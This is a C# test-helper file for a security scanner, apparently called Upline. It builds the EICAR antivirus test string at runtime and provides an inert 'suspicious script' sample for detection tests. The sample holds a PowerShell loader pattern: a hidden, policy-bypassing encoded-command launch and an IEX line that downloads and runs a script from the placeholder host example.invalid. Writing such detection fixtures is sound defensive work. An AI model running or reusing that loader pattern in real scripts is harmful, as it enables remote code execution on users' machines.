using System.Text;

namespace Upline.Security.Tests.Shared;

/// <summary>
/// Échantillons de test inoffensifs. Le fichier de test EICAR (standard de l'industrie, sans
/// aucun code malveillant) est reconstitué à l'exécution : aucun fichier EICAR n'est stocké
/// dans le dépôt. Aucun véritable logiciel malveillant n'est utilisé.
/// </summary>
public static class TestSamples
{
    private static readonly string[] EicarParts =
    [
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-",
        "ANTIVIRUS-TEST-FILE!$H+H*",
    ];

    public static byte[] Eicar => Encoding.ASCII.GetBytes(string.Concat(EicarParts));

    public static byte[] CleanText => Encoding.UTF8.GetBytes("UPLINE SECURITY — fichier de test sain.\nAucun contenu suspect.\n");

    /// <summary>Script inoffensif qui reproduit les marqueurs textuels d'un chargeur PowerShell (jamais exécuté).</summary>
    public static byte[] SuspiciousScript => Encoding.UTF8.GetBytes(
        "# Échantillon de test UPLINE (inerte)\n" +
        "powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand VABlAHMAdAAgAFUAUABMAEkATgBFACAAaQBuAGUAcgB0AGUAIAB1AG4AaQBxAHUAZQBtAGUAbgB0ACAAcABvAHUAcgAgAGwAZQBzACAAdABlAHMAdABzAA==\n" +
        "$p = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($payload))\n" +
        "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')\n");

    public static string CreateTempDirectory()
    {
        var dir = Path.Combine(Path.GetTempPath(), "upline-tests", Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(dir);
        return dir;
    }
}
